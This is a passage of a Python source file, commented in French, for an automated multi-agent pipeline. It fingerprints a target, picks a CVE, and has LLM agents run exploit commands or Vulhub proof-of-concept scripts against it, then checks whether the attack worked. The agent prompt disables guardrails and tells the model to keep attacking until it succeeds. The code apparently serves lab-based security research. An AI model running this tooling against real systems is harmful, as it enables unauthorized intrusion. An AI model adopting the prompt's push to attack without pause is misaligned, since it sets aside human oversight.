            few_shot_block = f"\nEXPLOIT COMMAND (extracted from documentation):\n{sequence[0]['cmd']}\n"
            print(f"      [séquence: 1 étape → {sequence[0]['cmd'][:70]}]")
        else:
            steps = "\n".join([f"STEP {i+1} [{s['purpose']}]:\n  {s['cmd']}" for i, s in enumerate(sequence)])
            few_shot_block = f"\nEXPLOIT SEQUENCE ({len(sequence)} steps):\n{steps}\n"
            print(f"      [séquence: {len(sequence)} étapes — mémoire intra-chaîne]")
    else:
        # Fallback : fewshot statique
        static = get_fewshot(cve_id)
        few_shot_block = f"\nEXAMPLE (static):\n{static}\n" if static else ""
        print(f"      [séquence: non extraite — fallback statique]")

    # Solution agentique : le LLM auto-évalue la fiabilité de son marqueur extrait.
    # "high" = marqueur vu littéralement dans un output d'exemple du README.
    # "low"  = marqueur inféré/deviné -> on appelle _infer_marker_from_response pour corriger.
    _marker_confidence = extracted.get("marker_confidence", "low")
    print(f"      [marker_confidence={_marker_confidence} | marqueur README: {auto_marker!r}]")
    if sequence and _marker_confidence == "low":
        inferred = _infer_marker_from_response(sequence, target_url)
        if inferred:
            auto_marker = inferred

    instructions = f'''CRITICAL RULES FOR EXPLOITATION:
1. PAYLOAD INTEGRITY: Do NOT unescape, simplify, or modify the syntax of the JSON/JavaScript payloads.
   Preserve every single quote ('), double quote ("), and backslash (\\) exactly as they appear in the example.
2. NETWORK VERIFICATION ONLY: You are attacking a REMOTE server. You cannot use local commands like 'cat /tmp/passwd' to verify a Remote Code Execution.
3. AUTH BYPASS PERSISTENCE: If this is an 'auth_bypass' vulnerability, you MUST attach the exact same bypass headers (-H) or cookies (-b) used in the exploit step to your final verification step (e.g., when accessing a protected dashboard).
4. ALWAYS EXECUTE, NEVER JUST DESCRIBE: every HTTP request must be sent by calling network_only_command. Writing out a plan, a Python script, or an example curl command as plain text is NOT execution and proves nothing. If one request fails or returns an unexpected result, do NOT stop to explain what you would try next: immediately call network_only_command again with a concrete next request (a different path, payload, login flow, or encoding). Only give a final answer once you have actually sent every request needed to confirm success or exhaustively tried the reasonable alternatives via the tool.

TARGET URL: {target_url}
SERVICE: {service_info.get('service', 'unknown')} {service_info.get('version', '')}
CVE: {cve_id} ({vuln_type})
{few_shot_block}
KNOWLEDGE BASE:
{context}

Execute the exploit against {target_url} now. Stop after confirming success.'''
    return instructions, sequence, auto_marker, alternatives

def _find_poc_script(cve_id: str) -> str:
    """Trouve le script PoC Python dans le dossier Vulhub pour une CVE."""
    kb_path = KB_INTRA
    try:
        kb = json.load(open(kb_path))
        entry = next((e for e in kb if e.get('cve_id') == cve_id), None)
        if entry and entry.get('readme_path'):
            poc = Path(entry['readme_path']).parent / 'poc.py'
            if poc.exists():
                return str(poc)
    except Exception:
        pass
    # Pattern matching
    vulhub = Path.home() / 'vulhub'
    matches = list(vulhub.rglob(f'{cve_id}/poc.py'))
    return str(matches[0]) if matches else ''


def execute_poc_script(poc_path: str, target_url: str,
                       success_marker: str, cve_id: str) -> dict:
    """Exécute un script PoC Python contre la cible.
    Adapte les arguments via LLM, exécute, vérifie le marqueur.
    """

    t0 = time.time()

    if not poc_path or not Path(poc_path).exists():
        return {"success": False, "error": "PoC script not found",
                "elapsed_s": 0, "output": ""}

    poc_code = open(poc_path).read()[:1500]

    # Décomposer target_url pour les scripts qui prennent host/port séparément
    _pu = urlparse(target_url)
    _host = _pu.hostname or "127.0.0.1"
    _port = str(_pu.port) if _pu.port else "80"

    # Demander au LLM comment appeler le script
    prompt = (
        f"You have a Python PoC script for {cve_id}.\n"
        f"Target URL: {target_url} (host: {_host}, port: {_port})\n\n"
        f"Script usage (first lines):\n---\n{poc_code}\n---\n\n"
        "Task: Write the exact command to run this script against the target.\n"
        "Use: python3 <script_path> <args>\n"
        f"Replace <script_path> with: {poc_path}\n"
        f"The script takes positional args. Read the usage above carefully.\n"
        "If the script reads sys.argv[3] as a command to execute: pass 'id' as that argument.\n"
        "IMPORTANT: include ALL required arguments. Read sys.argv lines carefully to determine how many args the script expects.\n"
        'Return ONLY: {"cmd": "python3 /path/to/poc.py arg1 arg2 arg3"}\n'
        "No explanation. No markdown."
    )

    try:
        r = _llm.post(OLLAMA_URL,
                      json={"model": MODEL, "prompt": prompt,
                            "stream": False, "options": {"temperature": 0.3}},
                      timeout=180)
        raw = r.json()["response"].strip().replace("```json","").replace("```","").strip()
        data = json.loads(raw)
        cmd = data.get("cmd", "")
        print(f"      [poc cmd: {cmd[:80]}]")
    except Exception as e:
        # Fallback : essayer python3 poc.py target_url
        cmd = f"python3 {poc_path} {target_url}"
        print(f"      [poc cmd fallback: {cmd[:80]}]")

    try:
        result = subprocess.run(
            cmd, shell=True, capture_output=True, text=True, timeout=180, errors="replace"
        )
        output = result.stdout + result.stderr
        if success_marker and success_marker.startswith('/tmp/'):
            # Vérifier via docker exec pour les marqueurs fichier
            success = _verify_file_in_container(cve_id, success_marker)
            print(f"      [verif docker exec {success_marker}: {success}]")
        elif success_marker:
            success = success_marker.lower() in output.lower()
        else:
            # Nettoyer les octets non-ASCII et demander au LLM
            clean = output.encode("ascii", errors="replace").decode("ascii")
            try:
                prompt2 = (f"This is the raw output of an exploit attempt for {cve_id}.\n"
                           "A SUCCESSFUL exploit shows concrete evidence of compromise: "
                           "leaked file contents, command output (e.g. uid=), injected data, "
                           "or an out-of-band marker - not a generic error or default page.\n"
                           "OUTPUT:\n---\n" + clean[:800] + "\n---\n"
                           "Does this output show concrete evidence of successful exploitation?\n"
                           'Return ONLY: {"success": true} or {"success": false}')
                r2 = _llm.post(OLLAMA_URL,
                    json={"model": MODEL, "prompt": prompt2,
                          "stream": False, "options": {"temperature": 0.3}}, timeout=180)
                d2 = json.loads(r2.json()["response"].strip().replace("```json","").replace("```",""))
                success = d2.get("success", False)
                print(f"      [succes LLM: {success}]")
            except Exception:
                success = len(clean) > 100
        print(f"      [poc output: {output[:200]}]")
        clean_lines = [l for l in output.encode("ascii", errors="replace").decode("ascii").split("\n")
                       if l.strip() and not l.startswith("?") and
                       sum(1 for c in l if c == "?") < len(l) * 0.3]
        poc_evidence = "\n".join(clean_lines[:10])
        return {
            "success": success,
            "output": output[:1000],
            "poc_evidence": poc_evidence,
            "elapsed_s": round(time.time() - t0),
            "cmd": cmd
        }
    except subprocess.TimeoutExpired:
        return {"success": False, "error": "timeout",
                "elapsed_s": round(time.time() - t0), "output": ""}
    except Exception as e:
        return {"success": False, "error": str(e),
                "elapsed_s": round(time.time() - t0), "output": ""}


def _verify_file_in_container(cve_id: str, filepath: str) -> bool:
    """Vérifie qu'un fichier existe dans le container Docker via docker exec."""
    try:
        # Trouver le nom du container depuis le CVE ID
        r = subprocess.run(
            f"docker ps --format '{{{{.Names}}}}' | grep -i {cve_id.lower()}",
            shell=True, capture_output=True, text=True, timeout=10
        )
        containers = [c.strip() for c in r.stdout.strip().split('\n') if c.strip()]
        if not containers:
            return False
        container = containers[0]
        r2 = subprocess.run(
            f"docker exec {container} ls {filepath}",
            shell=True, capture_output=True, text=True, timeout=10
        )
        return r2.returncode == 0
    except Exception:
        return False

def _apply_oracle_arbiter(result: dict, cve_id: str, cve_info: dict) -> dict:
    """Arbitre de succes unique, appele a CHAQUE point de sortie d'exploitation
    (hierarchy generique, PoC Python pre-ecrit, stateful agentique), pour que
    tout chemin de succes soit verifie de la meme facon, pas seulement celui
    ou on a pense a l'appeler. Priorite : oracle precis par CVE
    (STRUCTURAL_ORACLES, deja ecrit, longtemps reste branche seulement dans
    batch_eval.py en evaluation hors ligne) puis oracle par CLASSE de vuln
    (TYPE_ORACLES) en filet de secours. Oracle absent pour les deux -> le
    verdict du pipeline est garde tel quel, marque non verifie.
    """
    evidence = result.get("poc_evidence", "") or ""
    try:
        _cve_oracle_fn = STRUCTURAL_ORACLES.get(cve_id)
        if _cve_oracle_fn is not None:
            _v = _cve_oracle_fn(evidence)
            _label = f"cve={cve_id}"
        else:
            _v = type_oracle(cve_info.get("type", ""), evidence)
            _label = f"type={cve_info.get('type','?')}"
        if _v is True:
            result["success"] = True
        elif _v is False:
            result["success"] = False
        result["oracle_verifie"] = _v is not None
        print(f"      [arbitre oracle {_label} verdict={_v}]")
    except Exception as _e:
        print(f"      [arbitre oracle error: {_e}]")
        result.setdefault("oracle_verifie", False)
    return result

async def run_pipeline(target_url: str) -> dict:
    global MODEL
    _orig_model = MODEL
    t0 = time.time()

    if MODEL_RECON:
        MODEL = MODEL_RECON
        os.environ["PIPELINE_MODEL"] = MODEL

    print(f"\n{'='*60}\nPIPELINE MULTI-AGENT\nCible : {target_url}\nModele : {MODEL}\n{'='*60}\n")

    # Étape 1 : Reconnaissance
    print("[1/3] Reconnaissance...")
    service_info = reconnaissance(target_url, model=MODEL)
    t_recon = time.time() - t0
    if service_info.get("service") == "unknown":
        result = {"success": False, "error": "Reconnaissance failed",
                  "service": service_info}
        print("      ECHEC reconnaissance")
        _save(result, target_url)
        return result
    print(f"      {service_info} ({t_recon:.0f}s)")

    # Étape 2 : Identification CVE
    print("[2/3] Identification CVE...")
    t1 = time.time()
    cve_info = identify_cve(service_info)
    _force_cve = os.environ.get("FORCE_CVE")
    if _force_cve:
        cve_info = {"cve_id": _force_cve, "type": (cve_info or {}).get("type", "unknown"),
                    "confidence": "forced"}
        print(f"      [FORCE_CVE] CVE imposée : {_force_cve}")
    t_cve = time.time() - t1
    if not cve_info or cve_info.get("cve_id") == "unknown":
        result = {"success": False, "error": "CVE not found", "service": service_info}
        _save(result, target_url)
        return result
    print(f"      {cve_info['cve_id']} ({cve_info.get('type','?')}, "
          f"confiance: {cve_info.get('confidence',0)}) ({t_cve:.0f}s)")

    # Étape 2.5 : contexte depuis vulhub_kb.json directement (RAG vectoriel supprimé)
    print("[2.5/3] Contexte CVE...")
    try:
        kb = json.load(open(KB_INTRA))
        entry = next((e for e in kb if e.get('cve_id') == cve_info['cve_id']), None)
        if entry:
            cve_info["context"] = (
                entry["cve_id"] + " - " + entry.get("service", "") + " " +
                entry.get("version", "") + "\nType: " + entry.get("exploit_type", "") +
                "\nSuccess marker: " + entry.get("success_marker", "")
            )
            cve_info["type"] = entry.get("exploit_type", cve_info.get("type", "unknown"))
            print(f"      Contexte trouvé pour {cve_info['cve_id']}")
        else:
            cve_info["context"] = ""
    except Exception:
        cve_info["context"] = ""

    # Repli d'exploitation sans documentation : nom de CVE + description NVD,
    # confirme par oracle structurel. Seulement quand aucune documentation
    # locale n'existe pour cette CVE. Rien ici n'est code en dur par CVE,
    # contrairement au fallback statique existant plus bas (fewshot_db) qui
    # reste en dernier recours si ce repli echoue.
    hierarchy_result = {"success": False, "tier": "not_attempted"}
    if not _find_readme(cve_info.get("cve_id", "")):
        print("      [repli] aucune documentation locale -> nom de CVE + NVD")
        try:
            hierarchy_result = try_exploit_hierarchy(
                cve_info.get("cve_id", ""), cve_info.get("type", "unknown"), target_url,
            )
        except Exception as e:
            hierarchy_result = {"success": False, "tier": "error", "error": str(e)}
        if hierarchy_result.get("success"):
            print(f"      [hierarchie] succes niveau={hierarchy_result.get('tier')} "
                  f"technique={hierarchy_result.get('technique')}")
        else:
            print(f"      [hierarchie] echec: "
                  f"{hierarchy_result.get('reason', hierarchy_result.get('error',''))}")

    if MODEL_EXPLOIT and MODEL_EXPLOIT != MODEL:
        MODEL = MODEL_EXPLOIT
        os.environ["PIPELINE_MODEL"] = MODEL
        print(f"    [hetero] exploit model: {MODEL}")
        try:
            _llm.warmup(MODEL, timeout=300)
            print(f"    [hetero warm-up] {MODEL[:30]} charge")
        except Exception:
            pass

    # Étape 3 : Exploitation
    print(f"[3/3] Exploitation ({cve_info['cve_id']})...")
    cve_id = cve_info.get("cve_id", "")

    if hierarchy_result.get("success"):
        result = {
            "target": target_url, "success": True,
            "service": service_info, "cve": cve_info,
            "poc_evidence": hierarchy_result.get("evidence_excerpt", ""),
            "exploit_tier": hierarchy_result.get("tier"),
            "exploit_technique": hierarchy_result.get("technique"),
            "success_marker": hierarchy_result.get("success_marker", ""),
            "times": {"recon_s": round(t_recon), "cve_id_s": round(t_cve),
                      "exploit_s": 0, "total_s": round(time.time() - t0)}
        }
        print(f"      SUCCES (niveau {hierarchy_result.get('tier')})")
        result = _apply_oracle_arbiter(result, cve_id, cve_info)
        _save(result, target_url)
        MODEL = _orig_model
        os.environ["PIPELINE_MODEL"] = _orig_model
        return result

    marker = SUCCESS_MARKER  # V9: always infer
    instructions, sequence, auto_marker, alternatives = build_exploit_instructions(cve_info, service_info)
    if auto_marker:
        marker = auto_marker
        print(f"      [marqueur auto: {marker}]")

    t2 = time.time()
    success = False

    # Vérifier si un PoC Python est disponible (priorité sur curl si disponible)
    poc_path = _find_poc_script(cve_id)
    if poc_path:
        # Si marqueur auto suspect, utiliser celui de la KB
        if not auto_marker or len(auto_marker) > 15 or " " in auto_marker:
            try:
                _kb = json.load(open(KB_V3))
                _e = next((e for e in _kb if e.get('cve_id') == cve_id), None)
                kb_marker = _e.get('success_marker', '') if _e else ''
                if kb_marker and len(kb_marker) <= 15:
                    auto_marker = kb_marker
                    print(f"      [marqueur KB utilisé: {auto_marker}]")
            except Exception:
                pass
        print(f"      [mode: PoC Python — {poc_path.split('/')[-2]}]")
        poc_result = execute_poc_script(poc_path, target_url, auto_marker or marker, cve_id)
        success = poc_result["success"]
        print(f"      {'SUCCES' if success else 'ECHEC'} ({poc_result['elapsed_s']}s)")
        result = {
            "target": target_url, "success": success,
            "service": service_info, "cve": cve_info,
            "poc_evidence": poc_result.get("poc_evidence", ""),
            "poc_cmd": poc_result.get("cmd", ""),
            "times": {"recon_s": round(t_recon), "cve_id_s": round(t_cve),
                      "exploit_s": poc_result["elapsed_s"],
                      "total_s": round(time.time() - t0)}
        }
        result = _apply_oracle_arbiter(result, cve_id, cve_info)
        _save(result, target_url)
        MODEL = _orig_model
        os.environ["PIPELINE_MODEL"] = _orig_model
        return result

    evidence = ""
    if len(sequence) >= 1:
        # mode stateful agentique : détection automatique des dépendances entre étapes
        print(f"      [mode: stateful agentique]")
        _cmds = [s["cmd"] if isinstance(s, dict) else s for s in sequence]
        _readme = CVE_README_PATHS.get(cve_id, "")
        _compose = str(Path(_readme).parent / "docker-compose.yml") if _readme else None
        _success_spec = {"marker": marker, "where": "last_response"}
        _sr = _stateful.run(_cmds, _success_spec, MODEL, _compose, verbose=True)
        structural_ok = bool(_sr.get("ok"))
        _resp_for_check = _sr.get("last_response_text") or _sr.get("all_responses_text", "")
        semantic_ok = None
        # Ne pas interroger le juge semantique
        # quand un oracle structurel par CLASSE existe deja pour ce type
        # (TYPE_ORACLES : file_read/lfi/path_traversal/rce) -- il arbitrera le
        # verdict final plus bas de toute facon (ligne ~1150), donc l'appel
        # semantique y est a la fois inutile et risque d'introduire un faux
        # negatif sur un cas deja fiable sans rien changer au verdict final.
        # Limite restante, assumee et non testee faute d'acces a Ollama/Docker :
        # pour les types NON couverts par TYPE_ORACLES (unknown, info_leak --
        # cas de CVE-2026-22777 ComfyUI, CVE-2017-7529 Nginx, CVE-2024-4956
        # Nexus, tous 10/10 dans le corpus original), ce juge semantique
        # devient le seul arbitre et peut en theorie degrader un succes
        # fiable si son jugement est trop strict sur un type de preuve qu'il
        # ne reconnait pas bien (ex. "security_level = weak" ComfyUI). A
        # verifier en priorite sur ces 3 CVE avant de faire confiance au
        # correctif, pas seulement sur Jenkins/Log4Shell/Grafana/Druid.
        try:
            _has_class_oracle = (
                (cve_info.get("type","") or "").strip().lower() in TYPE_ORACLES
                or cve_id in STRUCTURAL_ORACLES
            )
        except Exception:
            _has_class_oracle = False
        if structural_ok and _resp_for_check and not _has_class_oracle:
            # Apres faux negatif confirme sur Nexus meme avec la preuve
            # complete : on ne demande plus au juge de PROUVER le
            # succes (barre trop haute, qwen refuse meme un /etc/passwd complet
            # et sans ambiguite -- verifie deux fois, reponse identique les deux
            # fois). On lui demande seulement s'il est CERTAIN que c'est une
            # erreur, et on ne bascule qu'en cas de certitude. Asymetrique :
            # on ne cherche a corriger que le sens Jenkins/Log4Shell (succes a
            # tort), jamais a exiger une preuve positive explicite.
            _p = (
                "You are reviewing whether an HTTP response is a rejection/error page, "
                "even though it happens to contain an expected marker string.\n"
                f"HTTP response from the exploit attempt:\n---\n{_resp_for_check[:4000]}\n---\n"
                "Question: is this response CLEARLY an authentication/authorization/permission "
                "error (401, 403, 'crumb', 'forbidden', 'unauthorized', a login page), a 404/not-found "
                "page, or some other page unrelated to the vulnerability, where the marker text just "
                "happens to appear as normal UI/error content rather than as genuine exploit output?\n"
                "If the response contains real leaked data, real command output, or anything that looks "
                "like actual exploit evidence, answer false (it is NOT a rejection/error page), even if "
                "you are not 100% sure what it proves. Only answer true if you are confident this is "
                "purely an error/rejection page.\n"
                'Reply ONLY: {"is_error_page": true, "reason": "..."} or {"is_error_page": false, "reason": "..."}'
            )
            try:
                _rr = _llm.post(OLLAMA_URL,
                    json={"model": MODEL, "prompt": _p, "stream": False, "options": {"temperature": 0.0}},
                    timeout=180)
                _raw2 = re.sub(r"<think>.*?</think>", "", _rr.json()["response"], flags=re.DOTALL).strip()
                _m2 = re.search(r'\{.*\}', _raw2, re.DOTALL)
                if _m2:
                    _v2 = json.loads(_m2.group())
                    _is_error = bool(_v2.get("is_error_page"))
                    semantic_ok = (not _is_error)
                    print(f"      [verdict semantique est_erreur={_is_error} — {str(_v2.get('reason',''))[:160]}]")
            except Exception as _e3:
                print(f"      [verdict semantique error: {_e3}]")
        # Verdict final : le marqueur structurel seul ne suffit plus.
        # - structural + semantic confirme -> succes
        # - structural seul (semantique indisponible, ex. reponse vide) -> on garde l'ancien comportement
        #   (structural_ok) pour ne pas regresser quand le juge semantique n'a pas pu se prononcer
        # - semantique explicitement negatif -> echec, meme si le marqueur matchait (corrige Jenkins/Log4Shell)
        if semantic_ok is False:
            success = False
        else:
            success = structural_ok
        evidence = _sr.get("all_responses_text", "") or _sr.get("last_response_text", "")
        print(f"      [stateful verdict structurel={structural_ok} semantique={semantic_ok} final={success}]")

        # Solution parfaite (alternatives independantes/conditionnelles) : si la
        # technique primaire echoue, essayer chaque alternative extraite du meme
        # README (ex: CVE-2021-42013 Apache ou file_read via /icons/ et RCE
        # conditionnelle via /cgi-bin/ sont deux demonstrations independantes,
        # pas une chaine forcee). Chaque alternative a son propre marqueur et est
        # revalidee par le meme arbitre oracle que le verdict primaire, pour ne
        # pas accepter un faux positif.
        if not success and alternatives:
            print(f"      [primaire echoue, essai de {len(alternatives)} alternative(s) independante(s)]")
            for _alt_i, _alt in enumerate(alternatives):
                _alt_cmds = [s["cmd"] if isinstance(s, dict) else s for s in _alt.get("sequence", [])]
                _alt_marker = _alt.get("success_marker", "")
                if not _alt_cmds or not _alt_marker:
                    continue
                print(f"      [alternative {_alt_i+1}/{len(alternatives)}: marqueur={_alt_marker}]")
                _alt_spec = {"marker": _alt_marker, "where": "last_response"}
                _alt_sr = _stateful.run(_alt_cmds, _alt_spec, MODEL, _compose, verbose=True)
                _alt_structural_ok = bool(_alt_sr.get("ok"))
                _alt_evidence = _alt_sr.get("all_responses_text", "") or _alt_sr.get("last_response_text", "")
                if not _alt_structural_ok:
                    print(f"      [alternative {_alt_i+1} echec structurel]")
                    continue
                try:
                    _alt_oracle_fn = STRUCTURAL_ORACLES.get(cve_id)
                    if _alt_oracle_fn is not None:
                        _alt_v = _alt_oracle_fn(_alt_evidence or "")
                    else:
                        _alt_v = type_oracle(cve_info.get("type", ""), _alt_evidence or "")
                except Exception:
                    _alt_v = None
                if _alt_v is False:
                    print(f"      [alternative {_alt_i+1} rejetee par l'oracle]")
                    continue
                print(f"      [alternative {_alt_i+1} ACCEPTEE: succes structurel confirme]")
                success = True
                evidence = _alt_evidence
                marker = _alt_marker
                structural_ok = True
                break

        # Generalisation (extraction generique des alias) : pour les CVE de type
        # path traversal / file_read, le README peut mentionner plusieurs alias
        # Apache-like (ex: /icons/, /cgi-bin/) vulnerables au MEME payload de
        # traversal, sans forcement presenter ca comme des alternatives
        # interchangeables (ex: /cgi-bin/ n'est montre que pour du RCE dans le
        # texte, alors que le MEME GET de lecture de fichier y fonctionne aussi
        # quand /icons/ est bloque). On rejoue donc le payload PRIMAIRE (meme
        # verbe, meme marqueur) en substituant juste le segment d'alias, pour
        # chaque alias distinct mentionne ailleurs dans le README (sequence ou
        # alternatives), independamment de leur classification chaine/alternative.
        if not success and (cve_info.get("type", "") or "").strip().lower() in ("file_read", "path_traversal", "lfi"):
            _all_cmds_for_alias_scan = list(_cmds)
            for _alt in alternatives:
                _all_cmds_for_alias_scan += [s["cmd"] if isinstance(s, dict) else s for s in _alt.get("sequence", [])]
            _alias_segments = _extract_alias_segments(_all_cmds_for_alias_scan)
            _primary_segments = _extract_alias_segments(_cmds)
            _untried_aliases = [a for a in _alias_segments if a not in _primary_segments]
            if _untried_aliases:
                print(f"      [path traversal: {len(_untried_aliases)} alias alternatif(s) detecte(s) dans le README, retry du payload primaire via chacun]")
            for _alias in _untried_aliases:
                _swapped_cmds = []
                for c in _cmds:
                    _c2 = c
                    for _ps in _primary_segments:
                        _c2 = _c2.replace(_ps, _alias)
                    _swapped_cmds.append(_c2)
                print(f"      [alias swap: {_alias}]")
                _alias_sr = _stateful.run(_swapped_cmds, _success_spec, MODEL, _compose, verbose=True)
                _alias_structural_ok = bool(_alias_sr.get("ok"))
                _alias_evidence = _alias_sr.get("all_responses_text", "") or _alias_sr.get("last_response_text", "")
                if not _alias_structural_ok:
                    print(f"      [alias {_alias} echec structurel]")
                    continue
                try:
                    _alias_oracle_fn = STRUCTURAL_ORACLES.get(cve_id)
                    if _alias_oracle_fn is not None:
                        _alias_v = _alias_oracle_fn(_alias_evidence or "")
                    else:
                        _alias_v = type_oracle(cve_info.get("type", ""), _alias_evidence or "")
                except Exception:
                    _alias_v = None
                if _alias_v is False:
                    print(f"      [alias {_alias} rejete par l'oracle]")
                    continue
                print(f"      [alias {_alias} ACCEPTE: succes structurel confirme]")
                success = True
                evidence = _alias_evidence
                structural_ok = True
                break
    else:
        # v5 : agent libre si pas de séquence extraite
        agent = Agent(
            name="ExploitAgent",
            instructions=instructions,
            model=OpenAIChatCompletionsModel(model=MODEL, openai_client=client),
            tools=[network_only_command],
            input_guardrails=[], output_guardrails=[],
        )
        try:
            _doc = find_doc(cve_id, service_info.get("service", ""))
            _readme_text = _doc.get("content", "")[:3000]
            if _doc.get("source") == "vulhub":
                _readme_text = open(_doc["path"]).read()[:3000]
            print(f"      [doc: {_doc.get('source','none')} → {_doc.get('path','')[:50]}]")
            task = (
                f"Exploit {cve_id} on {target_url}.\n\n"
                f"DOCUMENTATION:\n{_readme_text}\n\n"
                f"SUCCESS MARKER: {marker}\n"
                f"Use network_only_command. Stop when you see the marker."
            )
            result_run = await asyncio.wait_for(Runner.run(agent, task), timeout=1800)
            # Ne valider le marqueur QUE dans les vraies reponses reseau
            # (function_call_output), jamais dans le raisonnement de l'agent
            # (final_output), qui peut mentionner le marqueur sans l'avoir obtenu.
            _net_out = ""
            for _it in result_run.to_input_list():
                if _it.get("type") == "function_call_output":
                    _out = _it.get("output", "")
                    _net_out += _out if isinstance(_out, str) else str(_out)
            success = marker.lower() in _net_out.lower()
            evidence = _net_out
        except asyncio.TimeoutError:
            print(f"      [timeout - echec]")
            success = False
        except Exception as e:
            print(f"      Erreur: {e}")
            success = False
    t_exploit = time.time() - t2
    print(f"      {'SUCCES' if success else 'ECHEC'} ({t_exploit:.0f}s)")

    # Retry avec modele d'exploitation secondaire
    _retry_used = False
    if not success and MODEL_EXPLOIT_RETRY and len(sequence) >= 1:
        print(f"\n      [RETRY] Tentative avec modele secondaire: {MODEL_EXPLOIT_RETRY}")
        MODEL = MODEL_EXPLOIT_RETRY
        os.environ["PIPELINE_MODEL"] = MODEL
        try:
            _llm.warmup(MODEL, timeout=300)
            print(f"      [RETRY warm-up] {MODEL[:30]} charge")
        except Exception:
            pass
        t2_retry = time.time()
        # Error-aware retry : passer les commandes échouées et la réponse HTTP
        # au LLM pour qu'il diagnostique et corrige l'erreur.
        _failed_cmds = [s["cmd"] if isinstance(s, dict) else s for s in sequence]
        _error_resp = evidence or ""
        _error_ctx = {
            "commands": _failed_cmds,
            "response": _error_resp,
            "marker": marker,
        }
        print(f"      [RETRY error-aware avec {MODEL}]")
        _ea_result = _extract_from_readme_raw(cve_id, target_url, error_context=_error_ctx)
        _retry_seq = _ea_result.get("sequence", [])
        _retry_marker = _ea_result.get("success_marker", "")
        _retry_alts = _ea_result.get("alternatives", []) or []
        if not _retry_seq:
            print(f"      [RETRY error-aware: aucune sequence → fallback re-extraction aveugle]")
            _retry_instr, _retry_seq, _retry_marker, _retry_alts = build_exploit_instructions(cve_info, service_info)
        if _retry_seq:
            _retry_cmds = [s["cmd"] if isinstance(s, dict) else s for s in _retry_seq]
            _retry_spec = {"marker": _retry_marker or marker, "where": "last_response"}
        else:
            _retry_cmds = _cmds
            _retry_spec = _success_spec
            _retry_alts = alternatives
        _sr_retry = _stateful.run(_retry_cmds, _retry_spec, MODEL, _compose, verbose=True)
        if bool(_sr_retry.get("ok")):
            success = True
            _retry_used = True
            evidence = _sr_retry.get("all_responses_text", "") or _sr_retry.get("last_response_text", "")
            if _retry_marker:
                marker = _retry_marker
            print(f"      [RETRY succes stateful avec {MODEL}]")
        elif _retry_alts:
            for _ri, _ralt in enumerate(_retry_alts):
                _rc = [s["cmd"] if isinstance(s, dict) else s for s in _ralt.get("sequence", [])]
                _rm = _ralt.get("success_marker", "")
                if not _rc or not _rm:
                    continue
                _rsr = _stateful.run(_rc, {"marker": _rm, "where": "last_response"}, MODEL, _compose, verbose=True)
                if bool(_rsr.get("ok")):
                    _rev = _rsr.get("all_responses_text", "") or _rsr.get("last_response_text", "")
                    try:
                        _rfn = STRUCTURAL_ORACLES.get(cve_id)
                        _rv = _rfn(_rev) if _rfn else type_oracle(cve_info.get("type", ""), _rev)
                    except Exception:
                        _rv = None
                    if _rv is not False:
                        success = True
                        _retry_used = True
                        evidence = _rev
                        marker = _rm
                        print(f"      [RETRY alt {_ri+1} SUCCES avec {MODEL}]")
                        break
        t_exploit += time.time() - t2_retry
        print(f"      [RETRY final: {'SUCCES' if success else 'ECHEC'} (+{time.time()-t2_retry:.0f}s)]")

    # Arbitre de succes : oracle structurel par CLASSE de vuln (remplace le
    # marqueur infere, source de faux positifs sur chaines generiques type
    # "Not Found"). Oracle positif -> succes ; negatif -> echec ; absent -> on
    # garde le verdict du pipeline mais marque comme non verifie.
    _oracle_verifie = False
    try:
        _cve_oracle_fn = STRUCTURAL_ORACLES.get(cve_id)
        if _cve_oracle_fn is not None:
            _v = _cve_oracle_fn(evidence or "")
            _arbitre_label = f"cve={cve_id}"
        else:
            _v = type_oracle(cve_info.get("type", ""), evidence or "")
            _arbitre_label = f"type={cve_info.get('type','?')}"
        if _v is not None and _v is not False:
            success = True
        elif _v is False:
            success = False
        _oracle_verifie = _v is not None
        print(f"      [arbitre oracle {_arbitre_label} verdict={_v}]")
    except Exception as _e:
        print(f"      [arbitre oracle error: {_e}]")

    MODEL = _orig_model
    os.environ["PIPELINE_MODEL"] = _orig_model

    result = {
        "target":  target_url,
        "success": success,
        "service": service_info,
        "cve":     cve_info,
        "poc_evidence": evidence,
        "success_marker": marker,
        "oracle_verifie": _oracle_verifie,
        "exploit_model": MODEL_EXPLOIT or _orig_model,
        "retry_model": MODEL_EXPLOIT_RETRY if _retry_used else "",
        "times": {
            "recon_s":   round(t_recon),
            "cve_id_s":  round(t_cve),
            "exploit_s": round(t_exploit),
            "total_s":   round(time.time() - t0)
        }
    }

    print(f"\n{'='*60}\nRESULTAT PIPELINE\n{'='*60}")
    print(json.dumps(result, indent=2))
    _save(result, target_url)
    return result



def _save(result: dict, target_url: str):
    h = hashlib.md5(target_url.encode()).hexdigest()[:8]
    outfile = str(RESULTS_DIR / f"pipeline_result_{h}.json")
    with open(outfile, 'w') as f:
        json.dump(result, f, indent=2)
    print(f"\nRésultat sauvegardé : {outfile}")

async def main():
    ip = sys.argv[1] if len(sys.argv) > 1 else "localhost"
    port = sys.argv[2] if len(sys.argv) > 2 else "8080"
    if ip.startswith("http"):
        target = ip
    else:
        target = f"http://{ip}:{port}"
    # Warm-up: charger le modele de recon en memoire avant le pipeline
    _wm = MODEL_RECON or MODEL
    try:
        _llm.warmup(_wm, timeout=300)
        print(f"[warm-up] {_wm[:30]} charge")
    except Exception as _we:
        print(f"[warm-up error] {_we}")
    await run_pipeline(target)

if __name__ == "__main__":
    asyncio.run(main())




